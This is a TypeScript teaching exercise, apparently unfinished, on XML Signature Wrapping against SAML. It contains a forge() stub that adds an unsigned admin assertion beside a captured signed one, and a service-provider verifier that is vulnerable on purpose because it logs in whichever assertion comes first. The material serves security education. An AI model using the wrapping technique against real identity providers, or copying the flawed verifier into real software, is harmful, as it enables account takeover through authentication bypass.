// I AM NOT DONE

// XML Signature Wrapping: the signature stays valid because it still covers
// the assertion it always covered, while the service provider reads another
// one (Somorovsky et al., "On Breaking SAML: Be Whoever You Want to Be",
// USENIX Security 2012). SAML Core 2.0 section 5.4.2: "Signatures MUST
// contain a single <ds:Reference> containing a same-document reference to
// the ID attribute value of the root element of the assertion or protocol
// message being signed". Nothing says where else in the document the
// assertions sit. Attack the verifier below. response() puts its assertions
// in the order given, and the document order is what the verifier reads:
//
//	response("_r1", assertionA, assertionB)   // A comes first
//
// TODO:
//  1. Make forge return a response that verifyResponse logs in as
//     admin@example.com, without touching the signed assertion.
import { fields } from "../saml_model/world.ts";
import {
	assertion,
	child,
	digestOf,
	findAll,
	findById,
	nameIdOf,
	response,
	signedInfoValid,
	text,
	type XmlElement,
} from "../saml_model/xml.ts";

export function forge(captured: XmlElement): XmlElement {
	const signed = findAll(captured, "saml:Assertion")[0];
	if (signed === undefined) throw new TypeError("the captured response has no assertion");
	const attacker = assertion(fields("_attacker", "admin@example.com"));
	return response(captured.attrs.ID ?? "_wrapped", signed, attacker);
}

// The service provider under attack. It checks the signature, and it checks
// that the referenced element matches the digest. Then it logs in the first
// assertion it finds.
export async function verifyResponse(doc: XmlElement, idpKey: CryptoKey): Promise<string | null> {
	const signature = findAll(doc, "ds:Signature")[0];
	const signedInfo = signature === undefined ? undefined : child(signature, "ds:SignedInfo");
	const reference = signedInfo === undefined ? undefined : child(signedInfo, "ds:Reference");
	if (signature === undefined || signedInfo === undefined || reference === undefined) return null;
	if (!(await signedInfoValid(signedInfo, text(child(signature, "ds:SignatureValue")), idpKey))) return null;
	const referenced = findById(doc, (reference.attrs.URI ?? "").slice(1))[0];
	if (referenced === undefined || text(child(reference, "ds:DigestValue")) !== (await digestOf(referenced))) return null;
	const first = findAll(doc, "saml:Assertion")[0];
	return first === undefined ? null : nameIdOf(first);
}
